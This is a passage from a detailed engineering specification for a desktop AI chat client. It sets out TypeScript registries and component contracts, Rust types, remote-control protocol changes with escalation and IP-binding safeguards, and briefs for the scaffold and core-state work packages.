  /** keep the bottom pinned when the user is within 80px of it */
  stickToBottom?: boolean;
  onNearStart?: () => void;
  className?: string;
  ariaLabel?: string;
  role?: string;
}
export interface VirtualListHandle { scrollToIndex(i: number, align?: "start" | "center" | "end"): void; scrollToBottom(): void; isAtBottom(): boolean }
export function VirtualList<T>(p: VirtualListProps<T> & { handleRef?: React.Ref<VirtualListHandle> }): JSX.Element;

// hooks
export function useDismiss(ref: RefObject<HTMLElement>, onDismiss: () => void, opts?: { escape?: boolean; outside?: boolean; enabled?: boolean }): void;
export function useRovingFocus(containerRef: RefObject<HTMLElement>, opts: { selector: string; orientation?: "vertical" | "horizontal"; loop?: boolean }): void;
export function useResizeObserver(ref: RefObject<HTMLElement>, cb: (r: DOMRectReadOnly) => void): void;
export function useMediaQuery(q: string): boolean;
export function useEvent<A extends unknown[], R>(fn: (...a: A) => R): (...a: A) => R;   // stable callback
export function fuzzyScore(query: string, text: string): number | null;               // null = no match; higher = better
export function highlightMatch(text: string, query: string): ReactNode;
export function applyAppearance(s: Pick<Settings, "theme" | "accent" | "density" | "fontScale" | "codeFont" | "reduceMotion">): () => void; // returns unsubscribe for system listeners
```

### 4.6 Registries (`src/ui/registry/*`, P02)

#### 4.6.1 Layers (`layers.ts`)
```ts
export interface LayerHandle { id: number; close(): void }
/** Rendered through a portal into #rc-layers; pushes onto the layer stack while mounted. */
export function Layer(p: { onEscape?: () => void; trapFocus?: boolean; returnFocus?: boolean; children: ReactNode; zIndex?: "dropdown" | "sheet" | "dialog" | "palette" | "toast" | "tooltip" }): JSX.Element;
export const layers: { isAnyOpen(): boolean; top(): LayerHandle | null; closeTop(): boolean; subscribe(fn: () => void): () => void };
```

#### 4.6.2 Commands and keymap (`commands.ts`, `keymap.ts`)
```ts
export interface CommandContext {
  activeConvId: string | null;
  view: "chat" | "workspace";
  /** where keyboard focus is */
  focus: "composer" | "composer-empty" | "messages" | "attention" | "input" | "other";
  /** active conversation is running */
  running: boolean;
  /** active conversation has a pending approval */
  hasApproval: boolean;
  /** who triggered it; "remote" = a phone via the bridge */
  source: "desktop" | "remote";
}
export interface CommandDef {
  id: string;                    // "app.newChat", "chat.compact", "settings.open.providers"
  title: string;                 // "New chat"
  section: "General" | "Conversation" | "Composer" | "Models" | "Workspace" | "View" | "Settings" | "Library" | "Remote" | "Prompts" | "Developer";
  icon?: IconName;
  keywords?: string[];
  /** default accelerator(s), e.g. "Ctrl+Shift+N" or ["Ctrl+L", "/"]; user overrides from settings.keybindings */
  keys?: string | string[];
  /** keybinding fires even when focus is in an editable element (default: true for Ctrl/Alt combos except Ctrl+Alt, false otherwise) */
  allowInInput?: boolean;
  /** binding is global and owned elsewhere (desktop.quickAsk): shown in Settings ▸ Keyboard but skipped by the keymap and conflict detection */
  external?: boolean;
  /** hide from palette */
  hidden?: boolean;
  when?: (ctx: CommandContext) => boolean;
  run: (ctx: CommandContext, arg?: string) => void | Promise<void>;
  /** expose as a slash command */
  slash?: { name: string; hint: string; args?: string; remoteSafe?: boolean; modes?: ("chat" | "workspace")[] };
}
export function registerCommand(def: CommandDef): () => void;     // throws in dev if the id or slash name is already registered
export function registerCommands(defs: CommandDef[]): () => void;
export function getCommands(): CommandDef[];
export function useCommands(): CommandDef[];                         // re-renders on registry change
/** ctx overrides are merged over getCommandContext(); when ctx.source === "remote" a command without slash.remoteSafe is refused (returns false).
 *  Returns false when the id is unknown, `when` fails, or it was refused. */
export function runCommand(id: string, arg?: string, ctx?: Partial<CommandContext>): Promise<boolean>;
export function findSlash(name: string): CommandDef | undefined;
export function parseSlash(text: string): { name: string; arg: string } | null;
export function setCommandContextProvider(fn: () => Omit<CommandContext, "source">): void;   // P09 sets it; source defaults to "desktop"
export function getCommandContext(): CommandContext;
// keymap
export function installKeymap(opts: { getBindings: () => Record<string, string | string[] | null>; onEscape: (ctx: CommandContext) => boolean }): () => void;
export function normalizeAccelerator(e: KeyboardEvent): string | null;    // "Ctrl+Shift+K"; null for IME composition or AltGraph
export function effectiveKeys(id: string): string[];                       // [] = unbound
export function findConflicts(): { keys: string; ids: string[] }[];        // ignores `external` commands
```
`installKeymap` (called by P99) implements the modifier hygiene and the Esc rule (§2.12) using `layers` and the `onEscape` callback (P09 supplies "find bar / blur composer / double-Esc stop / page back"). Focus classification (`composer` vs `composer-empty`, `attention`) comes from `data-rc-focus` attributes and the composer's `data-empty` attribute.

**Command ids registered per package** (each package registers its own via a `register*()` function P99 calls):
- P09: `app.palette`, `app.newInView`, `app.newChat`, `app.newIncognito`, `app.openFolder`, `app.toggleSidebar`, `app.toggleInspector`, `app.prevConv`, `app.nextConv`, `app.searchMessages`, `app.settings`, `app.shortcuts`, `app.focusComposer`, `app.toggleTheme`, `app.viewChat`, `app.viewWorkspace`, `app.agents`, `app.library` (opens Library), `chat.rename`, `chat.editInstructions`, `chat.tags`, `chat.pin`, `chat.archive`, `chat.delete`, `chat.export.markdown|json|html`, `chat.print`, `chat.moveToProject`, `chat.moveToWorkspace`, `chat.detach`, `chat.stop`, `approval.allow`, `approval.deny`, `approval.allowAll`, `approval.review`, `workspace.locate` (arg = path), `app.artifacts`, slash `/help` (opens palette `/`), `/folder`, `/settings`.
- P08 (engine slash, all `slash` defs): `/compact [focus]` (remoteSafe), `/clear` (remoteSafe), `/new` (remoteSafe), `/init` (remoteSafe, workspace), `/review [focus]` (remoteSafe, workspace), `/summarize [focus]` (remoteSafe, workspace), `/mode <plan|read-only|ask|auto-edit|full>` (remoteSafe subject to caps), `/plan` (= /mode plan), `/cost` (remoteSafe), `/remember <fact>` (S), plus user commands from command folders (S). Every engine slash command acts on `ctx.activeConvId` (never reads `uiStore`).
- P10: `chat.copyLast`, `chat.prevVersion`, `chat.nextVersion`, `chat.regenerateLast`, `chat.continue`, `chat.jumpLatest`, `chat.find` (Ctrl+F), `pane.artifacts` (Alt+6).
- P11: `model.switch`, `model.browse`, `composer.attach`, `composer.cyclePermission`, `composer.insert` (hidden; arg = text), `composer.replyTool` (hidden; arg = callId), `composer.toggleWeb`, `composer.toggleComputer` (slash `/computer`), `composer.connectors` (slash `/mcp`), `composer.imageMode` (S), slash `/model`, `/web`.
- P12: `settings.open.<section>` for every section (palette "Settings: Providers"), `app.onboarding`, `usage.open`.
- P13: `pane.files` (Alt+1), `pane.changes` (Alt+2), `pane.plan` (Alt+3), `pane.terminal` (Ctrl+`, Alt+4), `terminal.new`, `terminal.run` (hidden; arg = command), `files.preview` (hidden; arg = workspace-relative or absolute path: opens Files and previews it), `changes.undoAll`, `changes.commit`, `changes.reviewTurn` (hidden; arg = turnId), `files.reveal`.
- P14: `library.open.assistants|prompts|projects|memory`, `prompt.insert.<id>` (one per template, section Prompts, hidden from the slash menu unless it has a shortcut), `prompt.new`, `assistant.new`, `project.new`, `chat.newWithAssistant` (arg = assistant id), slash per template `shortcut` (registration skips — and the editor rejects — a shortcut for which `findSlash(name)` already returns a different command, e.g. `/model`, `/review`).
- P15: `pane.tune` (Alt+5, slash `/params`), `pane.info` (Alt+7), `tune.previewRequest`.
- P16: `remote.toggle`, `remote.pair`, `remote.settings` (slash `/remote`).
- P07: `desktop.quickAsk` (`external: true`, hidden from palette, Rust global hotkey from `settings.desktop.quickAskHotkey`), `app.checkUpdates`, `app.openDataFolder`.

#### 4.6.3 Panes (`panes.ts`)
```ts
export interface PaneProps { convId: string | null; active: boolean }
export interface PaneDef {
  id: string;                         // "files" | "changes" | "plan" | "terminal" | "tune" | "info" | "artifacts"
  title: string;
  icon: IconName;
  modes: ("chat" | "workspace")[];
  order: number;
  /** order override per mode (Info is 15 in Chat, 70 in Workspace) */
  orderByMode?: Partial<Record<"chat" | "workspace", number>>;
  /** may be resized up to 60 % of the window and offers Fullscreen (Artifacts) */
  wide?: boolean;
  component: ComponentType<PaneProps>; // may be React.lazy
  badge?: (convId: string | null) => string | number | null;   // called inside a hook-safe subscriber; keep cheap
  /** subscribe for badge re-render */
  subscribe?: (fn: () => void) => () => void;
}
export function registerPane(def: PaneDef): () => void;
export function usePanes(mode: "chat" | "workspace"): PaneDef[];
export function openPane(id: string): void;    // calls the opener P09 installs (which uses setInspector from src/state/ui.ts)
export function setPaneOpener(fn: (id: string) => void): void;
```
Each pane component is rendered by P09 inside `<ErrorBoundary region="pane:<id>">`.

#### 4.6.4 Settings sections (`settingsSections.ts`)
```ts
export interface SettingsEntry { label: string; description?: string; keywords?: string[]; anchor: string }
export interface SettingsSectionDef {
  id: SettingsSection;
  title: string;
  icon: IconName;
  order: number;                       // general 10, appearance 20, providers 30, models 40, chat-defaults 50, agent 90, connectors 100, computer 110, remote 120, keyboard 130, usage 140, data 150, about 160
  component: ComponentType<{ anchor?: string }>;   // may be lazy
  entries: SettingsEntry[];            // for settings search
}
export function registerSettingsSection(def: SettingsSectionDef): () => void;
export function useSettingsSections(): SettingsSectionDef[];
/** extra search results that open somewhere else (P14 registers Library entries: "Library ▸ Prompts", each assistant/prompt by name) */
export interface ExternalSettingsEntry extends Omit<SettingsEntry, "anchor"> { group: string; open: () => void }
export function registerSettingsSearchEntries(provider: () => ExternalSettingsEntry[]): () => void;
export function getSettingsSearchEntries(): ExternalSettingsEntry[];
```

#### 4.6.5 Slots (`slots.ts`)
Cross-package components that a wave-2 package renders without importing another wave-2 package:
```ts
export interface SlotProps {
  "tune-editor": { mode: "conversation" | "defaults" | "assistant"; convId?: string; value?: ParamState; onChange?: (p: ParamState) => void; modelRef?: ModelRef };
  "file-preview": { root: string; path: string };
  "artifact-card": { artifactId: string };
  "assistant-picker": { convId: string | null; compact?: boolean };
  "prompt-picker": { onPick: (templateId: string) => void };
  /** convId + purpose "conversation" → edits that conversation; otherwise controlled via value/onChange (uses pickModel for "Browse all…") */
  "model-chip": { convId: string | null; purpose?: ModelPurpose; value?: ModelRef | null; onChange?: (ref: ModelRef | null) => void; allowNone?: boolean /* utility: "Same as chat" */ };
  "remote-badge": Record<string, never>;
  "project-editor": { projectId: string | null; onClose: () => void };
  "workspace-settings": { path: string; onClose: () => void };
}
export type SlotId = keyof SlotProps;
export function registerSlot<K extends SlotId>(id: K, component: ComponentType<SlotProps[K]>): () => void;
/** renders the registered component or `fallback` (default null) */
export function Slot<K extends SlotId>(p: { id: K; props: SlotProps[K]; fallback?: ReactNode }): JSX.Element | null;
```
Registered by: `tune-editor` P15, `file-preview` P13, `artifact-card` P10, `assistant-picker` P14, `prompt-picker` P14, `model-chip` P11, `remote-badge` P16, `project-editor` P14, `workspace-settings` P13. Rendered by: `remote-badge` P09 (title bar); `assistant-picker` P10 (chat empty state), P11 (+ menu), P15 (Tune header); `model-chip` P12, P13, P14; `tune-editor` P12, P14; `artifact-card` P10; `file-preview` P13 only; `project-editor` P09, P14; `workspace-settings` P09; `prompt-picker` P11. `ModelPurpose` comes from the frozen `src/core/types.ts`, so P02 never imports `src/state`.

#### 4.6.6 Toasts (`toast.ts`)
```ts
/** at most ONE action (Undo / Show details); never used for state the user must act on (§2.5) */
export interface ToastOptions { text: string; tone?: "neutral" | "ok" | "warn" | "danger"; action?: { label: string; run: () => void }; durationMs?: number /* default 4000; 0 = sticky */; id?: string }
export const toast: { show(o: ToastOptions | string): string; dismiss(id: string): void; subscribe(fn: () => void): () => void; list(): (ToastOptions & { id: string })[] };
export function ToastHost(): JSX.Element;   // bottom-center, max 3, aria-live polite (mounted by P09's AppLayout)
```

#### 4.6.7 Overlays (`overlays.ts`)
```ts
/** Component for uiStore.overlay {kind:"custom", id}. P09's OverlayHost renders it inside a Layer + ErrorBoundary; close via closeOverlay(). */
export function registerOverlay(id: string, component: ComponentType<{ props?: Record<string, unknown>; onClose: () => void }>): () => void;
export function getOverlay(id: string): ComponentType<{ props?: Record<string, unknown>; onClose: () => void }> | undefined;
```
Used by P16 (pair dialog: `registerOverlay("remote-pair", PairDialog)`; there is no separate `PairDialogHost`) and any S feature that needs a modal. Built-in kinds (`confirm`, `lightbox`, `json`, `shortcuts`, `computer-explainer`, `approval-review`) are rendered by P09; `model-picker` by P11's `ModelPickerHost`.

### 4.7 Wave-2 component contracts (what P99 composes)

```ts
// P09 src/shell/index.ts
export interface AppLayoutProps {
  chatView: ReactNode;          // <ChatView/> (P10)
  composer: ReactNode;          // <ComposerArea/> (P11)
  settingsPage: ReactNode;      // <SettingsPage/> (P12, lazy)
  libraryPage: ReactNode;       // <LibraryPage/> (P14, lazy)
  onboarding: ReactNode;        // <Onboarding/> (P12, lazy)
  overlays?: ReactNode;         // <ModelPickerHost/> (P11). Custom overlays (e.g. remote pairing) come from registerOverlay (§4.6.7)
}
export function AppLayout(p: AppLayoutProps): JSX.Element;   // also renders OverlayHost, ToastHost, Agents sheet, Review sheet, update banner
export function registerShell(): () => void;            // commands, context provider, pane opener, onEscape
// P10 src/chat/index.ts
export function ChatView(): JSX.Element;                // active conversation's message list, or its empty state (§2.15) when useIsEmpty(activeId)
export function registerChat(): () => void;             // artifacts pane, artifact-card slot, commands, perf HUD (dev)
// (P10's chat Markdown is internal to src/chat; other packages use P02's SimpleMarkdown)
// P11 src/composer/index.ts
export function ComposerArea(): JSX.Element;            // composer for active conversation (centered variant when empty)
export function ModelPickerHost(): JSX.Element;         // renders full picker for uiStore.overlay kind "model-picker" (calls onPick or applies to convId)
export function registerComposer(): () => void;         // commands, model-chip slot
// P12
export function SettingsPage(): JSX.Element;
export function Onboarding(): JSX.Element;
export function registerSettings(): () => void;         // core sections + commands
// P13
export function registerWorkspacePanes(): () => void;   // panes files/changes/plan/terminal, commands, file-preview & workspace-settings slots
// P14
export function LibraryPage(): JSX.Element;             // uiStore.page kind "library"
export function registerLibrary(): () => void;          // slots, library/prompt commands, settings search entries
// P15
export function registerTune(): () => void;             // panes tune/info (Info includes Context), tune-editor slot, commands
// P16
export function startRemoteBridge(): () => void;        // bridge + listeners; registers settings section, commands, remote-badge slot, "remote-pair" overlay
// P07
export function startDesktopIntegration(): () => void;  // notifications policy, attention, tray/quick/update/close listeners, settings→Rust sync
// P08
export function createEngine(deps: EngineDeps): EngineApi;   // src/engine/index.ts
// P03
export { providers, catalogStore } from "./providers";  // providers.init(deps) called in bootstrap
// P17
export const anthropicAdapter: DialectAdapter; export const responsesAdapter: DialectAdapter; export const geminiAdapter: DialectAdapter;  // geminiAdapter S
```
Empty-state layout: when the active conversation is empty (`useIsEmpty(activeId)`, i.e. `conv.messageCount === 0` — never `usePath(...).length`, which is `[]` while loading and would flash the empty state), `ChatView` renders the greeting/folder card and chips (§2.15) and `AppLayout` places `ComposerArea` vertically centered under it instead of docking it at the bottom; `ComposerArea` switches to its centered variant (`cp-centered`). While messages load for a non-empty conversation, ChatView shows the §2.15b skeleton and the composer stays docked. Suggestion chips call `runCommand("composer.insert", text)`.

### 4.8 Rust types (exact)

**net (P04)** — providers.md §6.2 types verbatim (`NetRequest`, `Framing`, `AuthStyle`, `AuthSpec`, `SseEvent`, `NetEvent`, `NetResponse`), with these changes: cancellation state is a `static CANCELS: OnceLock<Mutex<HashMap<u64, oneshot::Sender<()>>>>` (no `State`); `net_stream(req: NetRequest, on_event: Channel<NetEvent>)`; `pub fn client() -> &'static reqwest::Client`. **Binary bodies**: `NetRequest` gains `pub body_base64: Option<String>` (decoded and sent as raw bytes; error if both `body` and `body_base64` are set) and `pub response_type: Option<String>` (`"text"` default | `"base64"`); `NetResponse` becomes `{ status, headers, body: String /* text mode, else "" */, body_base64: Option<String> /* base64 mode */ }` with a 32 MiB response cap in base64 mode. Secrets: `SecretStatus { provider_id, present, hint, origin, backend: "credential-manager" | "file" }` (camelCase serde), commands per providers.md §7 with the `secret_rebind` native confirm (§3.8).

**workspace (P05)** — serde `rename_all = "camelCase"`:
```rust
pub struct GitFile { pub path: String, pub orig_path: Option<String>, pub index: String, pub worktree: String,
                     pub staged: bool, pub unstaged: bool, pub untracked: bool, pub conflicted: bool,
                     pub added: Option<u32>, pub removed: Option<u32> }
pub struct GitStatus { pub git_available: bool, pub is_repo: bool, pub root: Option<String>, pub branch: Option<String>,
                       pub upstream: Option<String>, pub ahead: u32, pub behind: u32, pub files: Vec<GitFile> }
pub struct GitDiff { pub text: String, pub truncated: bool }            // unified diff, capped 2 MiB
pub struct GitCommit { pub hash: String, pub short: String, pub subject: String, pub author: String, pub date: i64 }
pub struct GitCommitResult { pub hash: String, pub summary: String }
#[serde(tag = "t", rename_all = "camelCase")]
pub enum PtyEvent { Data { data: String }, Exit { code: Option<i32> } }   // data = UTF-8 decoded incrementally (no split chars)
pub struct PtyInfo { pub id: u32, pub cwd: String, pub shell: String, pub alive: bool, pub started_at: u64 }
pub struct FilePreview { pub kind: String /* "text" | "image" | "document" | "binary" | "too-large" */, pub text: Option<String>,
                         pub data_url: Option<String>, pub language: Option<String>, pub size: u64, pub truncated: bool,
                         pub pages: Option<u32> }
pub struct DiscardResult { pub reverted: Vec<String> /* tracked paths restored from git */, pub moved: Vec<String> /* untracked paths moved */,
                           pub backup_dir: Option<String> /* absolute; pass to git_restore_discarded */ }
```

**desktop (P07)**:
```rust
pub struct UpdateInfo { pub version: String, pub current_version: String, pub notes: Option<String>, pub date: Option<String> }
pub struct AppInfo { pub version: String, pub data_dir: String, pub log_dir: String, pub config_dir: String, pub webview_version: Option<String> }
```

**TypeScript mirrors and wrappers (P01, `src/core/rust.ts`)** — the one place TS knows Rust shapes. Interfaces with the same names and camelCase fields: `GitFile`, `GitStatus`, `GitDiff`, `GitCommit`, `GitCommitResult`, `DiscardResult`, `PtyEvent` (`{t:"data"; data: string} | {t:"exit"; code: number | null}`), `PtyInfo`, `FilePreview`, `Resolved`, `UpdateInfo`, `AppInfo`, `SecretStatus`, `NetRequest`, `NetResponse`, `NetEvent` (P03 may re-export the net ones), and `RemoteStatus`, `RemoteConfig`, `Pairing`, `DeviceInfo`, `AuditEntry`, `NetIface` (per remote-control.md §4.2). Typed wrappers (each a one-line `call<T>(…)`): `gitStatus(root)`, `gitDiff(root, {path?, staged, context?})`, `gitStage(root, paths)`, `gitUnstage(root, paths)`, `gitDiscard(root, paths)`, `gitRestoreDiscarded(root, backupDir)`, `gitCommit(root, message)`, `gitLog(root, limit?)`, `gitShow(root, path, rev)`, `filePreview(root, path, {maxBytes?, pages?})`, `pathsExist(paths)`, `preflightPaths(root, paths)`, `fileIndexInvalidate(root)`, `ptyOpen(root, {cwd?, shell?, cols, rows}, onEvent)` (creates the `Channel`), `ptyWrite`, `ptyResize`, `ptyKill`, `ptyList`, `appInfo()`, `openDataDir()`, `checkUpdate()`, `installUpdate()`, `writeTemp(name, content)`, `backupWrite(name, content)`, `artifactPut(id, version, content, mime)`, `artifactDrop(id)`, `desktopQuit()`, `projectInstructions(root)`. Consumers: P09 (branch, folder state), P10 (artifacts, folder card), P12 (app info, updates), P13 (all workspace ones), P07, P16.

**remote (P06)** — remote-control.md §4.2–§4.8 types verbatim.

### 4.9 Remote protocol v1 deltas (normative over remote-control.md §9)

- `AgentMode` adds `"plan"`.
- `ConvSummary`: replace `kind` with `mode: "chat" | "workspace"`; replace `computerUse`/`mcpOff` with `tools: { web: boolean; computer: boolean; connectors: number }` (count of enabled connectors); add `status: "idle" | "running" | "needs-you" | "unread" | "error"`, `projectName?: string`, `assistant?: { name: string; emoji: string }`.
- `ConvDetail` adds `plan?: { markdown: string; status: string }`.
- `RMessage` adds `parentId: string | null`, `siblings?: { index: number; count: number }`, `turnId?: string`, `notice?: boolean`. `images`/`toolImages`/attachments blob URLs are produced from BlobRefs (`/api/blob/{conv}/{msg}/{slot}/{idx}`; the bridge answers `blob.get` by reading the blob store and returning a data URL).
- `conv.update` patch: `{ title?, model?, agentMode?, pinned?, archived?, tools?: { web?: boolean; computer?: boolean } }`; `computer: true` and `agentMode: "full"` require `allowEscalation`.
- `chat.new` adds `assistantId?: string` and `projectId?: string`.
- New request `chat.version` `{convId, msgId, dir: "prev" | "next"}` → `{}` (write).
- New request `plan.decide` `{convId, decision: "approve-ask" | "approve-auto" | "revise", feedback?: string}` → `{}` (write; `approve-auto` needs `allowEscalation` only if it would exceed Ask).
- `PublicSettings` adds `assistants: { id: string; name: string; emoji: string }[]`, `workspaces: { path: string; name: string }[]` (replaces top-level `workspaces: string[]` in `sync`).
- The bridge (P16) uses `EngineApi` + stores instead of `RemoteHost`; semantics of every request are as in remote-control.md §5.4. Slash text from a phone goes through `engine().runSlash(convId, text, "remote")`.
- **Escalation clamps after defaults** (§3.4): for a device without `allowEscalation`, `chat.new` resolves the conversation with all defaults (assistant, project, workspace, settings) and then forces `agentMode` `full` → `ask` and `tools.computer` → false; `chat.send` re-checks the target conversation before its first send from that device; `plan.decide` `approve-auto` → Ask.
- **IP binding**: each device record stores `lastIp`. A valid session cookie presented from a different IP than `lastIp` is held (the WebSocket gets `bye{reason:"reconfirm"}`, HTTP gets 401 `{error:"reconfirm"}`) and the desktop is asked via `remote:reconnect-request`; `remote_confirm_reconnect(deviceId, true)` updates `lastIp`, `false` revokes the device. When `behindProxy` is true (`tailscale serve`, Cloudflare Tunnel) the check is skipped, because every request arrives from the proxy and that path is protected by the proxy's own identity layer. Default `idleExpiryDays` is 7.

---

## 5. Work packages

### 5.0 Waves, ownership and hand-off

- **Wave 1 (foundations)**: P00 is a short verbatim scaffold (manifests + frozen contract files) and gates builds; start it first. P01–P06 start in parallel immediately (they code against §4) and run their verification once P00 has landed.
- **Wave 2 (features)**: P07–P17 consume wave-1 outputs. They do not import each other (exceptions noted) and connect through stores, `engine()`, registries and slots.
- **Wave 3**: P99 wires everything, deletes legacy code, and runs the full acceptance (§7).
- Every package ends with a hand-off note (in its final message, not a file) listing: files created, public exports, deviations from the spec, known gaps, any edits P99 must make (e.g. `lib.rs` registrations), **dependency requests** (§0.1 rule 9), and (TS packages) the entry-reachable bundle size of its code (§0.1 rule 12).
- Strictly disjoint ownership: the `owns` lists below never overlap. P99 alone may make minimal integration edits to other files and must list them.

| Id | Title | Wave | Depends on |
|---|---|---|---|
| P00 | Scaffold: manifests and frozen contracts | 1 | — |
| P01 | Core state, storage, migration, search | 1 | P00 (build only) |
| P02 | Design system, primitives and registries | 1 | P00 (build only) |
| P03 | Provider layer core + params schema | 1 | P00 (build only) |
| P04 | Rust net proxy, secrets, MCP UTF-8 fix | 1 | P00 (build only) |
| P05 | Rust workspace backend (hygiene, index, git, pty, preview, JPEG) | 1 | P00 (build only) |
| P06 | Remote server (Rust) + phone web client | 1 | P00 (build only) |
| P07 | Desktop integration (tray, quick ask, notifications, updater, artifacts protocol) | 2 | P00, P01, P02 |
| P08 | Engine (turns, tools, approvals, rewind, compaction, slash, MCP manager) | 2 | P00, P01, P02, P03 |
| P09 | App shell (title bar, sidebar, inspector frame, attention bar, palette) | 2 | P00, P01, P02, P03 |
| P10 | Chat view, Markdown, artifacts | 2 | P00, P01, P02, P03 (reads P07's command contract §3.8; runtime only) |
| P11 | Composer and model picker | 2 | P00, P01, P02, P03 |
| P12 | Settings pages, onboarding, usage | 2 | P00, P01, P02, P03 (reads P07's command contract §3.8; runtime only) |
| P13 | Workspace panes (Files, Changes, Plan, Terminal) | 2 | P00, P01, P02, P03, P05 |
| P14 | Library: projects, assistants, prompts, memory, knowledge | 2 | P00, P01, P02, P03 |
| P15 | Tune and Info panes (Info incl. Context breakdown) | 2 | P00, P01, P02, P03 |
| P16 | Remote bridge and desktop remote UI | 2 | P00, P01, P02, P03, P06 |
| P17 | Native dialects: Anthropic (M), Responses and Gemini (S) | 2 | P00, P03 |
| P99 | Integration, legacy removal, full acceptance | 3 | all |

### P00 — Scaffold: manifests and frozen contracts (wave 1)

**Owns**: `package.json`, `package-lock.json`, `vite.config.ts`, `vitest.config.ts`, `tsconfig.json`, `tsconfig.test.json`, `quick.html`, `scripts/check-bundle.mjs`, `src-tauri/Cargo.toml`, `src-tauri/Cargo.lock`, `src/core/types.ts`, `src/core/engine.ts`, `src/providers/types.ts`, `src/state/createStore.ts`.

**Brief**: Write the manifests in §6 verbatim and run `npm install` and `cargo check --manifest-path src-tauri/Cargo.toml --all-targets` so the lockfiles resolve. Record `rustc -V` (must be 1.92.x) and `node -v` (≥ 20). **Tauri version alignment**: the current lock has `tauri 2.12.7`, `tauri-plugin-dialog 2.6.0`, `tauri-plugin-opener 2.7.3` and `@tauri-apps/api 2.12.5`. Keep `tauri` on 2.12.x (`~2.12` in Cargo.toml) and add each new plugin with `cargo add <plugin>@<version>` choosing the newest release whose `tauri` requirement is satisfied by 2.12.x and that builds on 1.92; then pin it in Cargo.toml with `~<major.minor>` (or `=` if needed) and record the resolved versions. Never run a blanket `cargo update`; JS `@tauri-apps/*` packages stay on the minors matching the Rust crates (the Tauri CLI refuses mismatched majors/minors). If a pinned crate does not build on 1.92, choose the newest version that does, pin it with `=`, and record it. Write `src/core/types.ts` (§4.1), `src/state/createStore.ts` (§4.2), `src/core/engine.ts` (§4.3) and `src/providers/types.ts` (§4.4) **verbatim**. `vite.config.ts` must add `quick.html` as a build input only when `src/quick/main.tsx` exists (so the legacy build keeps working). `scripts/check-bundle.mjs`: read `dist/.vite/manifest.json`, take the `index.html` entry chunk plus its static `imports` recursively, sum raw and gzip (`zlib.gzipSync`) sizes, print a table (per chunk and total), exit 1 if > 350 KB raw or > 110 KB gzip; `--report` prints without failing. Run it once on the legacy build and record the **baseline** in the hand-off. Run `npm run tauri dev` once with the current (legacy) `tauri.conf.json` to confirm the dev server still starts with the new manifests. Do not touch `index.html`, `tauri.conf.json`, `lib.rs`, `build.rs` or any legacy file. After P00, nobody else changes dependencies (§0.1 rule 9).

**Acceptance**: `npx tsc --noEmit -p tsconfig.json` reports no errors in the four contract files and the legacy app still typechecks; `npx tsc --noEmit -p tsconfig.test.json` runs (no test files yet is fine); `npm run build` succeeds (legacy app); `cargo check --manifest-path src-tauri/Cargo.toml --all-targets` succeeds; `npx vitest run` exits 0 with "no tests" allowed (`passWithNoTests`); bundle baseline recorded; resolved Tauri crate/plugin versions recorded.

### P01 — Core state, storage, migration, search (wave 1)

**Owns**: `src/core/tauri.ts`, `src/core/rust.ts`, `src/core/format.ts`, `src/core/tree.ts`, `src/core/diff.ts`, `src/core/toolinfo.ts`, `src/core/templates.ts`, `src/core/__tests__/**`, `src/state/**` (except `src/state/createStore.ts`, written by P00), `src/storage/**`, `src/search/**`.
**Reads**: legacy `src/store.ts`, `src/types.ts`, `src/utils.ts`, `src/agent.ts` (lineDiff, MODE_INFO, toolTitle), `src/computer.ts` (computerTitle), `src/mcp.ts`, `src/App.tsx` (conversation helpers), performance.md §2–§3, §3.8/§4.8 (Rust command contracts for `core/rust.ts`), remote-control.md §4.2 (remote types).

**Brief**: Implement every export in §4.2 exactly. Key points:
1. Use P00's `createStore`/`useStore`/`shallowEqual` (do not modify that file). All hooks live in `src/state/hooks.ts`; `stream.ts`, `actions.ts`, `ui.ts` export no hooks (§0.1 rule 10).
2. Stores and actions (§3.2) with immutable updates; actions enqueue persistence through `PersistQueue` (performance.md §2.4): idle flush (timeout 1 s), one transaction per flush, urgent `flushPersistence()`; `bootstrapState` itself registers `visibilitychange → hidden` and `pagehide` flushes; P07 calls it on quit (§3.12). `registerBeforeQuit`/`runBeforeQuitHooks`. `incognito` conversations are never persisted (§3.3 Incognito). UI actions in `src/state/ui.ts` (`setView` per §1.2, `pickModel` resolves when the picker calls `onPick` or the overlay closes, `confirm` likewise). Engine-only run actions. `streamStore` with the visibility-aware flush (§3.2) and `onFlush`. LRU of 5 loaded conversations with `pinMessages` and automatic pinning of running / waiting / queued conversations.
3. IndexedDB `routerchat` schema (§3.3) with a tiny promise wrapper (no new dependency). `ChatRepo` internal module in `storage/repo.ts`. `navigator.storage.persist()` at bootstrap; `storagePersisted`, `requestPersistentStorage`. `BootstrapError` codes for the recovery screen; `exportRawBackup`, `resetDatabase`.
4. Migration from v0.3 (§3.3, all of items 0–10 and "Web-search defaults"): reads legacy `keyval-store`/`keyval` key `routerchat.conversations.v1` with raw IndexedDB (or idb-keyval), batches of 10, idempotent (`migrating` flag), `migrationAttempts` (stop auto-retry after 2), per-conversation/per-message try/catch, reference release, id fill/re-id, `meta.migrated` id map, progress callback, tree conversion, `turnId`, mode/tools mapping, `openrouter:` refs, blob ingestion of all data URLs, `toolMeta.previous/after` → gzip blobs + `hunks`, debug: full for the newest 20 assistant messages, summaries for older; legacy always-allow mapping; Developer mode on; What's new content. Legacy key deletion only under §3.3 item 9 (id map complete, backup written via `backup_write`, ≥ 14 days, not skipped) — `backup_write` is a P07 command, available at runtime after P99; when it's missing (`call` rejects) deletion is simply postponed. Interrupted pending messages are marked at bootstrap (§3.3). Settings v1 → v2 mapping table (§3.3) in `storage/settings.ts` with `loadSettings()`, `saveSettings()`, `DEFAULT_SETTINGS` (§4.1); `settings.ts` must not import `db.ts` or anything that does (the quick window imports it). Do **not** store the API key in v2 settings; expose `legacyApiKey()`/`clearLegacyApiKey()` (§4.2) which P03 uses (via `ProvidersDeps`) to move it into Credential Manager.
5. Message tree helpers (`core/tree.ts`) and tree actions (append, sibling select, delete with re-parent + undo, clear with undo, branchToNew, setLeaf) exactly as §3.3.
6. Blobs: `ingestDataUrl`, `ingestBytes` (SHA-256 via `crypto.subtle`, dedupe, thumbnails via `createImageBitmap` + `OffscreenCanvas`, gzip via `CompressionStream`, `memoryOnly` map for incognito; decode data URLs manually (base64 → bytes), never `fetch(dataUrl)`), `readBlobText`, `resolveBlobForApi` (LRU 12), `useBlobUrl` (LRU 200 object URLs, revoke on evict), GC 30 s after start (also marks memory-only refs), `applyScreenshotRetention(convId)` used by the engine.
7. Debug store (full records cap 200 / 25 MB, then downgrade to summaries capped at 20,000) + 20-entry ring.
8. Usage rows (`recordUsage`, `queryUsage`), drafts (`kv`), layout persistence.
